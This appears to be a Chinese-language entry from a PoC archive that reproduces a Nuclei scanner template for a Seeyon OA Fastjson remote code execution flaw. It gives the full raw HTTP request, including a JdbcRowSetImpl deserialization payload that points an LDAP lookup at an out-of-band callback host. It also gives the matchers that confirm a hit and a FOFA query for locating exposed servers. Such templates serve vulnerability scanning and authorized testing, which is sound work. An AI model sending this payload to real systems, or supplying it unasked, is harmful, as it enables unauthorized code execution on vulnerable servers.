---
title: 'seeyon-oa-fastjson-rce: Seeyon OA Fastjson Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: Seeyon OA Fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-oa-fastjson-rce.yaml
biupoc_url: https://poc.biu.life/ti/vaka7zkI0xsgztY9E-_WTcdJYrRQmM0jd6wKs20AOlz3HK5fsTbXt0cO7CFRgyrIhU8xQtrLN-acT3EPIP3bXADd_wu9eOCa5g-47P74
references:
- https://github.com/RayScri/A8-OA-seeyon-RCE
- https://qkl.seebug.org/vuldb/ssvid-99116
- https://cn-sec.com/archives/654968.html
- https://disk.scan.cm/All_wiki/POChouse-main/%5B%2B%5D%20%E5%8D%8F%E5%90%8C%E5%8A%9E%E5%85%ACOA%E7%B3%BB%E7%BB%9F/Seeyon-%E8%87%B4%E8%BF%9COA/A8-FastJson%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96RCE
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://github.com/emadshanab/Goby_POC10
- https://mygit.osfipin.com/release/121573780
- https://zhuanlan.zhihu.com/p/590761106
- https://github.com/SleepingBag945/dddd
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9C%20OA%20A8%20htmlofficeservlet%20getshell%20%E6%BC%8F%E6%B4%9E/
---

# seeyon-oa-fastjson-rce: Seeyon OA Fastjson Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vaka7zkI0xsgztY9E-_WTcdJYrRQmM0jd6wKs20AOlz3HK5fsTbXt0cO7CFRgyrIhU8xQtrLN-acT3EPIP3bXADd_wu9eOCa5g-47P74) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seeyon OA Fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seeyon OA Fastjson is vulnerable to RCE.

## PoC

```yaml
id: seeyon-oa-fastjson-rce

info:
  name: Seeyon OA Fastjson Remote Code Execution
  author: SleepingBag945
  severity: critical
  description: Seeyon OA Fastjson is vulnerable to RCE.
  reference:
    - https://github.com/achuna33/MYExploit/blob/8ffbf7ee60cbd77ad90b0831b93846aba224ab29/src/main/java/com/achuna33/Controllers/SeeyonController.java
    - https://github.com/hktalent/scan4all/blob/main/pocs_go/seeyon/SeeyonFastjson.go
  classification:
    cwe-id: CWE-94,CWE-502
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="致远互联-OA"
  tags: seeyon,oa,rce,fastjson,oast,vuln

http:
  - raw:
      - |
        POST /seeyon/main.do?method=changeLocale HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        _json_params={"v47":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"xxx":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{{interactsh-url}}","autoCommit":true}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: body
        words:
          - "com.alibaba.fastjson.JSONException"
# digest: 4a0a0047304502207a72e2b01f5cd688a8ee63fe9e04dda373a43d015da5d9bfad9e67afbb26ef71022100d9082f532129fb52a0962a804b5915d1e1abb6420d23d484435a618ea9dac75f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeyon-oa-fastjson-rce-seeyon-oa-fastjson-remote-code-execution.yaml`](../../pocs/2025/2025_seeyon-oa-fastjson-rce-seeyon-oa-fastjson-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-oa-fastjson-rce.yaml
- https://github.com/RayScri/A8-OA-seeyon-RCE
- https://qkl.seebug.org/vuldb/ssvid-99116
- https://cn-sec.com/archives/654968.html
- https://disk.scan.cm/All_wiki/POChouse-main/%5B%2B%5D%20%E5%8D%8F%E5%90%8C%E5%8A%9E%E5%85%ACOA%E7%B3%BB%E7%BB%9F/Seeyon-%E8%87%B4%E8%BF%9COA/A8-FastJson%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96RCE
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://github.com/emadshanab/Goby_POC10
- https://mygit.osfipin.com/release/121573780
- https://zhuanlan.zhihu.com/p/590761106
- https://github.com/SleepingBag945/dddd
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9C%20OA%20A8%20htmlofficeservlet%20getshell%20%E6%BC%8F%E6%B4%9E/
